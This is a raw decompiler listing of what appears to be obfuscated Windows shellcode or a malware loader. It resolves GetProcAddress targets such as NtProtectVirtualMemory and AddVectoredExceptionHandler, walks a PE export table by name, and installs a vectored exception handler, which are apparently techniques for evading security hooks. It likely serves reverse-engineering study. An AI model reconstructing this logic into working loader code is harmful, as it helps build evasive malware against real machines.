```c
0040017b        *(arg14 - -0xcafebaa8) = arg4
00400184        *(arg14 - -0xcafebaa0) = arg6
0040018d        *(arg14 - -0xcafeba98) = arg7
00400196        *(arg14 - -0xcafeba90) = arg5
0040019f        *(arg14 - -0xcafeba88) = arg12
004001a8        *(arg14 - -0xcafeba80) = arg13
004001b1        __builtin_memset(dest: arg14 - -0xcafeba08, ch: 0, count: 0x70)
0040023d        __builtin_strcpy(dest: arg14 - -0xcafebed8, src: "GetSystemTimeAsFileTime")
0040026c        void* hModule = *(arg14 - -0xcafebb50)
0040027a        *(arg14 - -0x7ffdad3c9010) = hModule
0040028f        *(arg14 - -0x7ffdad3c9008) = 0xcafebed8
0040029e        *(arg14 - -0xcafeb998) = hModule
004002ae        *(arg14 - -0xcafeb990) = 0x7ffdad3c9010
004002b7        *(arg14 - -0xcafeb988) = arg2
004002c2        *(arg14 - -0xcafeb9a0) = 0x7ffdad3d7647
00400300        __builtin_memcpy(dest: arg14 - -0xcafeb950, 
00400300            src: "\x95\x75\x3c\xad\xfd\x7f\x00\x00\x72\x00\x00\x00\x00\x00\x00\x00\xcf\xd6\x80\x"
00400300        "b0\xfd\x7f\x00\x00\xb8\xba\xfe\xca\x00\x00\x00\x00\xa5\x75\x3c\xad\xfd\x7f\x00\x
00400300                00", 
00400300            count: 0x28)
00400312        *(arg14 - -0xcafeb948) = arg8
0040031c        *(arg14 - -0xcafeb940) = arg9
00400326        *(arg14 - -0xcafeb938) = arg10
00400337        *(arg14 - -0xcafeb930) = arg11
00400391        __builtin_memset(dest: arg14 - -0xcafeb8d8, ch: 0, count: 0x50)
0040039d        IMAGE_EXPORT_DIRECTORY* rax_2 = zx.q(*(arg14 + sx.q(*(arg14 + 0x3c)) + 0x88))
004003aa        *(arg14 - -0xcafeb980) = rax_2
004003b4        *(arg14 - -0xcafeb97c) = 0
004003bc        int32_t rdx_2 = *(&rax_2->NumberOfNames + arg14)
004003c3        int32_t r8_2 = neg.d(rdx_2)
004003cd        int32_t r14_1 = sx.d(r8_2.b)
004003cd        
004003db        if (r14_1 u>> 0x18 u<= r8_2 u>> 0x18)
004003db            r14_1 = r8_2
004003db        
004003f3        int64_t* r12_3 = arg14 - -0xcafeb988
004003f3        
004003f7        if (((r14_1 & r8_2) | rdx_2) s>= 0)
00400418            *(arg14 - -0xcafec7e8) = 0
00400420            *(arg14 - -0x7ffdad3c9010) = 0
00400428            *(0x7ffdad3c9008 + arg14) = 0
0040043e            __builtin_strncpy(dest: arg14 - -0xcafebe18, src: "GetCurrentThreadId", 
0040043e                count: 0x13)
0040047c            __builtin_memcpy(dest: arg14 - -0xcafeb990, 
0040047c                src: "\x6f\x00\x00\x00\x00\x00\x00\x00\x64\x00\x00\x00\x00\x00\x00\x00\xfd\x7a\x"
0040047c            "3d\xad\xfd\x7f\x00\x00", 
0040047c                count: 0x18)
00400483            *r12_3 = hModule
0040048e            void* var_a8 = arg14
004004a3            void* rax_5 = (&GetProcAddress)(hModule, lpProcName: 0xcafebe18)
004004ad            *(arg14 - -0xcafec2b0) = rax_5
004004bb            *(arg14 - -0x7ffdad3c9030) = rax_5
004004ce            __builtin_strncpy(dest: arg14 - -0xcafebec0, src: "NtProtectVirtualMemory", 
004004ce                count: 0x17)
004004e3            *(arg14 - -0xcafeb9f8) = 0
00400513            void* hModule_1 = *(arg14 - -0xcafebfb0)
0040052a            __builtin_memcpy(dest: arg14 - -0xcafeb990, 
0040052a                src: "\x79\x00\x01\x00\x00\x00\x00\x00\x79\x00\x01\x00\x00\x00\x00\x00\xfd\x7f\x"
0040052a            "3d\xad\xfd\x7f\x00\x00", 
0040052a                count: 0x18)
00400531            *r12_3 = hModule_1
0040053c            void* var_a8_1 = arg14
0040054b            *(arg14 - -0xcafec1a8) =
0040054b                (&GetProcAddress)(hModule: hModule_1, lpProcName: 0xcafebec0)
00400562            *(arg14 - -0x7ffdad3c9038) = *(arg14 - -0xcafebfc0)
00400575            __builtin_strcpy(dest: arg14 - -0xcafebf10, src: "AddVectoredExceptionHandler")
004005b0            void* hModule_2 = *(0xcafebb50 + arg14)
004005c6            __builtin_memcpy(dest: arg14 - -0xcafeb990, 
004005c6                src: "\xf7\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x26\x86\x"
004005c6            "3d\xad\xfd\x7f\x00\x00", 
004005c6                count: 0x18)
004005cd            *r12_3 = hModule_2
004005d8            void* var_a8_2 = arg14
004005e0            void* (* AddVectoredExceptionHandler)(uint32_t First, 
004005e0                PVECTORED_EXCEPTION_HANDLER Handler) =
004005e0                (&GetProcAddress)(hModule: hModule_2, lpProcName: 0xcafebf10)
004005ea            *(arg14 - -0xcafec2c8) = AddVectoredExceptionHandler
004005f5            *(0xcafeb9a0 + arg14) = 0x7ffdad3d86e5
00400603            *(0xcafeb998 + arg14) = -0x60f015b570221411
0040060e            *(arg14 - -0xcafeb990) = 0x7ffdad3c8000
00400618            void* var_a8_3 = arg14
00400625            void* result = AddVectoredExceptionHandler(First: 1, Handler: 0x7ffdad3c10e0)
0040062c            *(arg14 - -0xcafec0f0) = result
004008c0            return result
004008c0        
0040064f        char* rcx_1 = 0xcafeb8c8 + arg14
00400658        int64_t* r9_3 = 0xcafeb8c0 + arg14
00400661        char* r10_2 = 0xcafeb8b8 + arg14
0040066a        int16_t* r11_3 = 0xcafeb8ba + arg14
0040067d        int32_t r14_5 = 0
00400680        int64_t* var_80_1 = r12_3
00400685        char* var_68_1 = rcx_1
0040068a        int64_t* var_78_1 = r9_3
0040068a        
0040068f        while (true)
0040068f            IMAGE_EXPORT_DIRECTORY* rax = rax_2
0040069b            int64_t rdx_4 = sx.q(r14_5)
004006a7            uint64_t rdx_6 =
004006a7                zx.q(*(zx.q(*(&rax_2->AddressOfNames + arg14)) + arg14 + (rdx_4 << 2)))
004006aa            *rcx_1 = 0
004006ad            *r12_3 = rdx_6
004006b8            *r9_3 = 0x7ffdad3c6a06
004006be            *r11_3 = 0
004006c7            *r10_2 = 0
004006d9            int32_t r12_4 = 0
004006d9            
004006e8            while (true)
004006e8                *(0xcafeb978 + arg14) = r12_4
004006eb                int64_t rax_12 = sx.q(r12_4)
004006ee                int32_t r11_4 = sx.d(*(arg14 + rax_12 + 0x14e078))
004006fc                int32_t r8_4 = sx.d(*(arg14 + rdx_6 + rax_12))
00400704                int32_t rdx_8 = r11_4 - r8_4
00400709                int32_t rax_14 = neg.d(rdx_8)
0040070b                int32_t rdx_9 = rdx_8 | rax_14
0040070b                
0040071e                if (rax_14 u>> 0x18 u> rdx_9 u>> 0x18)
0040071e                    rdx_9 = rax_14
0040071e                
00400721                uint64_t rdx_10 = zx.q(rdx_9 s>> 0x1f)
00400724                int64_t r9_6 = sx.q(rdx_10.d)
00400731                int64_t r10_6 = r9_6 & 0x7ffdad3c63b0
00400737                uint64_t rcx_4 = zx.q(r9_6.d) & 0xad3c63b0
00400737                
00400740                if (r9_6.d u< r10_6.d)
00400740                    rcx_4 = rdx_10
00400740                
00400758                uint64_t rdx_11 = rdx_10 << 0x20
00400758                
00400762                if (r9_6.d u>= (r10_6 u>> 0x20).d)
00400762                    rdx_11 = r9_6 & 0x7ffd00000000
00400762                
00400779                if (((0x7ffdad3c6b93 & not.q(r9_6)) | rcx_4 | rdx_11) == 0x7ffdad3c63b0)
004007be                    *(0xcafeb97c + arg14) = r14_5 + 1
004007c1                    rax_2 = rax
004007c4                    int32_t rcx_6 = *(&rax->NumberOfNames + arg14)
004007cd                    int32_t rdx_12 = 0xfffffffe - r14_5
004007dc                    int32_t r10_13 = (r14_5 + 1 - rcx_6) & (rcx_6 | rdx_12)
004007e6                    int32_t r11_5 = sx.d(r10_13.b)
004007e6                    
004007f4                    if (r11_5 u>> 0x18 u<= r10_13 u>> 0x18)
004007f4                        r11_5 = r10_13
004007f4                    
004007f8                    r14_5 += 1
00400803                    r12_3 = var_80_1
00400808                    rcx_1 = var_68_1
0040080d                    r9_3 = var_78_1
0040080d                    
00400818                    if (((r11_5 & r10_13) | (rdx_12 & rcx_6)) s< 0)
00400818                        break
00400818                    
⚠️0040083b                    0x7ffdad3c75a5(zx.q(r8_4), rdx_6, arg8, arg9, arg14)
0040083d                    void* var_a8_5 = arg14
00400847                    (*(0xcafeb980 + arg14))()
00400849                    void* var_a8_6 = arg14
0040084e                    (*r12_3)()
00400779                else if (r11_4.b == 0)
⚠️00400886                    0x7ffdad3c75a5(
00400886                        zx.q(*(zx.q(*(&rax->AddressOfFunctions + arg14)) + arg14 + (zx.q(*(
00400886                            zx.q(*(&rax->AddressOfNameOrdinals + arg14)) + arg14
00400886                            + (rdx_4 << 1))) << 2))), 
00400886                        rdx_4, arg8, arg9, arg14)
00400888                    void* var_a8_8 = arg14
00400892                    (*(0xcafeb980 + arg14))()
00400894                    void* var_a8_9 = arg14
0040089e                    (*var_80_1)()
0040077e                else
00400790                    *var_78_1 = 0x7ffdad3c684c
00400793                    *r11_3 = 0x8ca5
00400799                    *r10_2 = 0x80
0040079e                    r12_4 += 1
004007a1                    continue
004007a1                
004008a0                void* var_a8_10 = arg14
004008aa                return (*(arg14 - -0xcafeb990))()
```